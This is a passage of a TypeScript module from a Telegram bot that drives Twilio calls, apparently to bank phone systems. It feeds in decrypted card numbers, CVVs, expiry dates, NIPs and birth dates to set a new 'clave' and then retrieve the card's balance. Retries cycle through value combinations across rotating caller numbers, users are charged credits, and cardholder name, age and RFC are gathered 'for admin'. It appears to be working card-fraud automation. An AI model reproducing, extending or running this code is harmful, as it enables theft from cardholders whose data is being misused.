                await startCallProgress(saldoSid, log.chatId, "saldo", log.cardLast4 ?? "", 0, true);
              }

            } else {
              void startCallProgress(saldoSid, log.chatId, "saldo", log.cardLast4 ?? "", 0);
            }
            logger.info({ saldoSid, card: log.cardLast4 }, "auto saldo call after clave_already_set");
          } catch (saldoErr) {
            logger.error({ saldoErr }, "failed to start saldo call after clave_already_set");
            await refundSaldoCreditOnce(log.id, log.telegramUserId, SALDO_COST).catch(() => {});
            if (state.pendingSaldo) {
              stopCallProgress(callSid);
              notifyMasaldoComboEnd(log.chatId, false, callSid);
            }
            await sendMessageQueued(
              log.chatId,
              "❌ No se pudo consultar el saldo. Usá `/ss <tarjeta>` para consultarlo.",
            );
          }
        } else {
          // Sin créditos suficientes para el saldo.
          if (state.pendingSaldo) {
            stopCallProgress(callSid);
            notifyMasaldoComboEnd(log.chatId, false, callSid);
          }
          await sendMessageQueued(
            log.chatId,
            "Sin créditos suficientes para consultar el saldo. Usá `/ss <tarjeta>` cuando tengas crédito.",
          );
        }
        return;
      }

      const currentCombo = state?.comboIndex ?? -1;
      console.log("[combo]", JSON.stringify({ log: log.id, currentCombo }));
      const nextCombo    = currentCombo + 1;
      const maxRetryCombos = MAX_CLAVE_CALL_ATTEMPTS - 1;

      if (
      !state?.succeeded &&
      nextCombo < CLAVE_COMBINATIONS.length &&
        nextCombo < maxRetryCombos
      ) {
        if (await isLogCanceled(log.id)) return;
        // Hay combinaciones por probar → lanzar nueva llamada.
        const combo       = CLAVE_COMBINATIONS[nextCombo]!;
        const stateMetadata = state as ClaveState & Record<string, unknown>;
        const retryState  = {
          ...initialClaveState(state?.pendingSaldo ?? false),
          comboIndex: nextCombo,
          combo,
          pendingSaldo: state?.pendingSaldo,
          rfcForAdmin: stateMetadata.rfcForAdmin,
          ageForAdmin: stateMetadata.ageForAdmin,
          cardholderNameForAdmin: stateMetadata.cardholderNameForAdmin,
        };
        // Distribuir reintentos entre los números de salida configurados
        // (round-robin por índice de combo).
        const fromNumbers = await getTwilioFromNumbers();
        const fromNumber  = fromNumbers.length > 0
          ? fromNumbers[nextCombo % fromNumbers.length]
          : config.twilio.phoneNumber;
        // En el flujo combinado (/saldo): migrar la barra existente al nuevo SID
        // sin borrarla, para que el usuario siga viendo "Fase 1/2" durante el
        // reintento. En el flujo normal simplemente detener la barra anterior.
        if (!state?.pendingSaldo) {
          stopCallProgress(callSid);
        }
        try {
          const retrySid = await initiateCall({
            telegramUserId: log.telegramUserId,
            chatId:         log.chatId,
            extension:      decryptField(log.extension)  ?? "",
            includeToken:   log.includeToken ?? false,
            callType:       "clave",
            cardExpiry:     decryptField(log.cardExpiry)  ?? undefined,
            cardCvv:        decryptField(log.cardCvv)     ?? undefined,
            // NIP, CP y teléfono son fijos: se reinyectan aunque la columna venga vacía.
            cardNip:        decryptField(log.cardNip)     || FIXED_CLAVE_NIP,
            birthDate:      decryptField(log.birthDate)   ?? undefined,
            age:            decryptField(log.age)         ?? undefined,
            postalCode:     decryptField(log.postalCode)  || FIXED_CLAVE_CP,
            phone:          decryptField(log.cardPhone)   || FIXED_CLAVE_PHONE,
            newClave:       decryptField(log.newClave)    ?? undefined,
            fromNumber,
            initialQuestionState: retryState as unknown as Record<string, unknown>,
          });
          if (state?.pendingSaldo && await isLogCanceled(log.id)) {
            await cancelOwnedCall(retrySid, log.telegramUserId).catch((cancelErr) =>
              logger.warn({ cancelErr, retrySid }, "could not cancel retry after parent cancellation"),
            );
            return;
          }
          if (state?.pendingSaldo) {
            // Flujo combinado: reusar el mensaje de progreso ya visible.
            retainCallProgress(callSid, retrySid, nextCombo);
          } else {
            // Flujo normal: no se muestra barra en reintentos (attempt > 0 retorna).
            void startCallProgress(retrySid, log.chatId, "clave", log.cardLast4 ?? "", nextCombo);
          }
        } catch (retryErr) {
          logger.error({ retryErr }, "failed to start clave retry call");
          await failClave(TEXTO_FALLO[state?.failReason ?? "unknown"] ?? "❌ No se logró");
        }
        return;
      }

      // Se alcanzó el límite de seis llamadas o se agotaron las combinaciones.
      await failClave(TEXTO_FALLO[state?.failReason ?? "unknown"] ?? "❌ No se logró");
    } else if (state?.pendingSaldo) {
      // Flujo combinado (/saldo): clave exitosa → lanzar automáticamente la
      // consulta de saldo con la misma tarjeta.
      const card = decryptField(log.extension) ?? "";
      const fromNumbers = await getTwilioFromNumbers();
      const fromNumber = fromNumbers.length > 0 ? fromNumbers[0] : config.twilio.phoneNumber;

      const st = state as unknown as Record<string, unknown>;

      try {
        if (await isLogCanceled(log.id)) return;
        const saldoSid = await initiateCall({
          telegramUserId: log.telegramUserId,
          chatId:         log.chatId,
          extension:      card,
          cardExpiry:     decryptField(log.cardExpiry) ?? undefined,
          cardCvv:        decryptField(log.cardCvv) ?? undefined,
          newClave:       decryptField(log.newClave) ?? undefined,
          includeToken:   log.includeToken ?? false,
          callType:       "saldo",
          fromNumber,
          initialQuestionState: {
            adminReportPending: true,
            saldoResultFormat: "detailed",
            rfcForAdmin: typeof st["rfcForAdmin"] === "string"
              ? st["rfcForAdmin"]
              : encryptField(""),
            ageForAdmin: typeof st["ageForAdmin"] === "string"
              ? st["ageForAdmin"]
              : null,
            cardholderNameForAdmin: typeof st["cardholderNameForAdmin"] === "string"
              ? st["cardholderNameForAdmin"]
              : null,
          },
        });
        if (await isLogCanceled(log.id)) {
          await cancelOwnedCall(saldoSid, log.telegramUserId).catch((cancelErr) =>
            logger.warn({ cancelErr, saldoSid }, "could not cancel child call after parent cancellation"),
          );
          return;
        }
        // El nuevo registro ya guarda los valores con cifrado de columna.
        // La llamada de clave no debe conservarlos después de esta transferencia.
        await db
          .update(callLogsTable)
          .set(WIPE_SENSITIVE)
          .where(eq(callLogsTable.id, log.id));
        // Mutar la barra de progreso de clave (Fase 1/2) a saldo (Fase 2/2)
        // reutilizando el mismo mensaje de Telegram en lugar de borrarlo y crear uno nuevo.
      // Si la barra de la fase 1 ya no existe, se crea una nueva en fase 2
      // para que el usuario vea la transicion aunque el handle se haya perdido.
      if (!transitionCallProgress(callSid, saldoSid)) {
        await startCallProgress(saldoSid, log.chatId, "saldo", log.cardLast4 ?? "", 0, true);
      }
        logger.info({ saldoSid, card: log.cardLast4 }, "auto saldo call initiated after clave");
      } catch (saldoErr) {
        logger.error({ saldoErr }, "failed to start auto saldo call after clave");
        await db
          .update(callLogsTable)
          .set(WIPE_SENSITIVE)
          .where(eq(callLogsTable.id, log.id))
          .catch((wipeErr) => logger.warn({ wipeErr }, "no se pudo limpiar llamada de clave"));
        // Devolver el crédito de saldo: la clave sí quedó grabada, pero la
        // consulta de saldo nunca arrancó.
        await refundSaldoCreditOnce(log.id, log.telegramUserId, SALDO_COST).catch((e) =>
          logger.warn({ e }, "no se pudo devolver crédito de saldo"),
        );
        notifyMasaldoComboEnd(log.chatId, false, callSid);
        await sendMessageQueued(
          log.chatId,
          "✅ Clave generada, pero no se pudo consultar el saldo automáticamente.\n" +
          "Usá `/ss <tarjeta>` para consultarlo.",
        );
      }
    }
  }
}

async function downloadRecording(
  url: string,
  authHeader: string,
  attempts = 6,
): Promise<Buffer> {
  let lastError: unknown;
  for (let i = 0; i < attempts; i++) {
    try {
      const resp = await fetch(url, {
        headers: { Authorization: authHeader },
      });
      if (resp.ok) {
        return Buffer.from(await resp.arrayBuffer());
      }
      lastError = new Error(`HTTP ${resp.status}`);
    } catch (err) {
      lastError = err;
    }
    // La grabación puede tardar en estar disponible; esperar y reintentar.
    await new Promise((r) => setTimeout(r, 2000));
  }
  throw lastError ?? new Error("No se pudo descargar la grabación");
}

/**
 * `bot.telegram.sendAudio` a veces falla por un corte de red transitorio
 * (visto en una llamada real: `ECONNRESET` subiendo el archivo) sin que haya
 * nada mal con la llamada ni con el audio en sí -- solo un hiccup de red. Sin
 * reintento, ese hiccup hacía perder por completo el audio/saldo de una
 * llamada que en todo lo demás había terminado bien, y el usuario recibía
 * "Hubo un error procesando la grabación" aunque la llamada sí funcionó.
 */
async function sendAudioResilient(
  chatId: string,
  source: Buffer,
  filename: string,
  caption: string,
  attempts = 3,
): Promise<void> {
  let lastError: unknown;
  for (let i = 0; i < attempts; i++) {
    try {
      await bot.telegram.sendAudio(chatId, { source, filename }, { caption });
      return;
    } catch (err: any) {
      lastError = err;
      const retryAfter: number | undefined = err?.response?.parameters?.retry_after;
      if (retryAfter !== undefined) {
        // 429: no reintentar inmediatamente — esperar el tiempo indicado.
        if (i < attempts - 1) {
          await new Promise((r) => setTimeout(r, (retryAfter + 1) * 1000));
        }
      } else if (i < attempts - 1) {
        await new Promise((r) => setTimeout(r, 1500));
      }
    }
  }
  throw lastError;
}

async function handleRecording(body: Record<string, string>): Promise<void> {
  const callSid = body["CallSid"];
  const recordingUrl = body["RecordingUrl"];
  const duration = body["RecordingDuration"];
  if (!callSid || !recordingUrl) return;

  const log = await findLog(callSid);
  if (!log) {
    logger.warn({ callSid }, "recording received for unknown call");
    return;
  }
  if (log.status === "canceled") return;

  // Nunca adjuntar credenciales de Twilio a una URL que no sea de Twilio.
  if (!isTwilioUrl(recordingUrl)) {
    logger.warn({ callSid }, "recording url is not a twilio url; ignoring");
    return;
  }

  const previousState = log.questionState && typeof log.questionState === "object"
    ? log.questionState as Record<string, unknown>
    : {};
  if (
    previousState["recordingDelivery"] === "sending" ||
    previousState["recordingDelivery"] === "delivered" ||
    previousState["recordingDelivery"] === "stored"
  ) return;
  const recordingClaim = { ...previousState, recordingDelivery: "sending" };
  if (!await claimCallbackState(log, recordingClaim)) return;

  // Flujo de saldo: si el saldo ya fue capturado via speech recognition, el
  // texto ya se envió desde handleTwiml. Solo queda mandar el audio recortado.
  if (log.callType === "saldo") {
    const saldoState = log.questionState as SaldoState | null;
    if (hasSaldoResult(saldoState)) {
      const mp3Url    = `${recordingUrl}.mp3`;
      const authHeader =
        "Basic " +
        Buffer.from(`${config.twilio.accountSid}:${config.twilio.authToken}`).toString("base64");
      try {
        const audio   = await downloadRecording(mp3Url, authHeader);
        // La grabación puntual dura como máximo 15 s. El recortador elimina el
        // aire inicial/final, pero conserva las pausas naturales de la cantidad.
        const trimmed = await trimBalanceAudio(audio, 0);
        if (await isLogCanceled(log.id)) return;
        const filename = log.cardLast4
          ? `saldo-${log.cardLast4}.mp3`
          : `saldo-${log.extension}.mp3`;
        await sendAudioResilient(log.chatId, trimmed, filename, "");
      } catch (err) {
        logger.warn({ err, callSid }, "no se pudo enviar audio de saldo");
        await db.update(callLogsTable)
          .set({
            questionState: { ...recordingClaim, recordingDelivery: "failed" } as any,
          })
          .where(and(
            eq(callLogsTable.id, log.id),
            eq(callLogsTable.questionState, recordingClaim as any),
            ne(callLogsTable.status, "canceled"),
          ));
        return;
      }
      await db
        .update(callLogsTable)
        .set({
          recordingUrl: `${recordingUrl}.mp3`,
          recordingDurationSec: duration ?? null,
          questionState: { ...recordingClaim, recordingDelivery: "delivered" } as any,
        })
        .where(and(
          eq(callLogsTable.id, log.id),
          eq(callLogsTable.questionState, recordingClaim as any),
          ne(callLogsTable.status, "canceled"),
        ));
      return;
    }
  }

  // Flujo de clave: solo guardar la URL de la grabación, sin enviar nada al usuario.
  // La notificación de éxito ya se manda desde el callback del cuestionario.
  if (log.callType === "clave") {
    await db
      .update(callLogsTable)
      .set({
        recordingUrl: `${recordingUrl}.mp3`,
        recordingDurationSec: duration ?? null,
        questionState: { ...recordingClaim, recordingDelivery: "stored" } as any,
      })
      .where(and(
        eq(callLogsTable.id, log.id),
        eq(callLogsTable.questionState, recordingClaim as any),
        ne(callLogsTable.status, "canceled"),
      ));
    return;
  }

  const mp3Url = `${recordingUrl}.mp3`;
  const authHeader =
    "Basic " +
    Buffer.from(
      `${config.twilio.accountSid}:${config.twilio.authToken}`,
    ).toString("base64");

  try {
    const audio = await downloadRecording(mp3Url, authHeader);

    let transcription = "";
    try {
      transcription = await transcribeAudio(audio, `llamada-${callSid}.mp3`);
    } catch (err) {
      logger.error({ err, callSid }, "transcription failed");
    }

    // De la llamada completa nos quedamos solo con el tramo del saldo, tanto en
    // el texto como en el audio. Si no se logra aislar, usamos el completo.
    const balanceText = extractBalanceText(transcription);
    const balanceAudio = balanceText
      ? await trimBalanceAudio(audio)
      : audio;
    if (await isLogCanceled(log.id)) return;

    const targetLabel = displayTarget(log);
    const filename = log.cardLast4
      ? `saldo-tarjeta-${log.cardLast4}.mp3`
      : `saldo-ext-${log.extension}.mp3`;

    let audioDelivered = true;
    try {
      await sendAudioResilient(
        log.chatId,
        balanceAudio,
        filename,
        balanceText
          ? `💰 Saldo de la ${targetLabel}`
          : `📞 Llamada a la ${targetLabel} (no se detectó el saldo; audio completo)`,
      );
    } catch (audioError) {
      audioDelivered = false;
      logger.warn({ audioError, callSid }, "recording audio delivery failed");
    }
    if (await isLogCanceled(log.id)) return;
    const gotResult = Boolean(balanceText && extractAmount(balanceText));
    let resultDelivered = false;
    if (gotResult) {
      const richState = log.questionState as Record<string, unknown> | null;
      const richMetadata = richState && (
        typeof richState["rfcForAdmin"] === "string" ||
        typeof richState["ageForAdmin"] === "string" ||
        typeof richState["cardholderNameForAdmin"] === "string" ||
        richState["saldoResultFormat"] === "detailed"
      )
        ? {
            rfc: decryptField(richState["rfcForAdmin"] as string) ?? undefined,
            age: typeof richState["ageForAdmin"] === "string"
              ? decryptField(richState["ageForAdmin"] as string) ?? undefined
              : undefined,
            name: typeof richState["cardholderNameForAdmin"] === "string"
              ? decryptField(richState["cardholderNameForAdmin"] as string) ?? undefined
              : undefined,
            createdAt: log.createdAt,
          }
        : undefined;
      resultDelivered = await sendMessageQueued(
        log.chatId,
        formatBalanceMessage(transcription, buildCardPrefix(log), richMetadata),
        undefined,
        true,
      );
      if (resultDelivered) await sendDataLookupPrompt(log.chatId, log.id);
    } else {
      resultDelivered = await sendMessageQueued(
        log.chatId,
        "⚠️ Hubo un error al consultar el saldo, inténtalo de nuevo.",
        undefined,
        true,
      );
    }

    const finalState = {
      ...recordingClaim,
      transportStatus: "completed",
      recordingDelivery: audioDelivered ? "delivered" : "failed",
      resultDelivery: resultDelivered ? "delivered" : "failed",
      ...(gotResult
        ? { succeeded: true, balanceText }
        : { succeeded: false, balanceText: undefined, failReason: "no_balance" }),
    };
    const updated = await db
      .update(callLogsTable)
      .set({
        status: gotResult && resultDelivered ? "completed" : gotResult ? "error" : "failed",
        questionState: finalState as any,
        recordingUrl: mp3Url,
        recordingDurationSec: duration ?? null,
        transcription: transcription || null,
      })
      .where(and(
        eq(callLogsTable.id, log.id),
        eq(callLogsTable.questionState, recordingClaim as any),
        ne(callLogsTable.status, "canceled"),
      ))
      .returning({ id: callLogsTable.id });
    if (updated.length) {
      notifyMasaldoComboEnd(log.chatId, gotResult, callSid);
      notifyMassCallEnd(log.chatId, callSid, gotResult, gotResult ? undefined : "no_balance");
    }
  } catch (err) {
    if (await isLogCanceled(log.id)) return;
    logger.error({ err, callSid }, "failed to process recording");
    const failedState = { ...recordingClaim, recordingDelivery: "failed" };
    const failed = await db
      .update(callLogsTable)
      .set({
        status: "error",
        errorMessage: String(err),
        questionState: failedState as any,
      })
      .where(and(
        eq(callLogsTable.id, log.id),
        eq(callLogsTable.questionState, recordingClaim as any),
        ne(callLogsTable.status, "canceled"),
      ))
      .returning({ id: callLogsTable.id });
    if (!failed.length) return;
    notifyMasaldoComboEnd(log.chatId, false, callSid);
    notifyMassCallEnd(log.chatId, callSid, false);
    await sendMessageQueued(
      log.chatId,
      "❌ Hubo un error procesando la grabación de la llamada.",
    );
  }
}

export default router;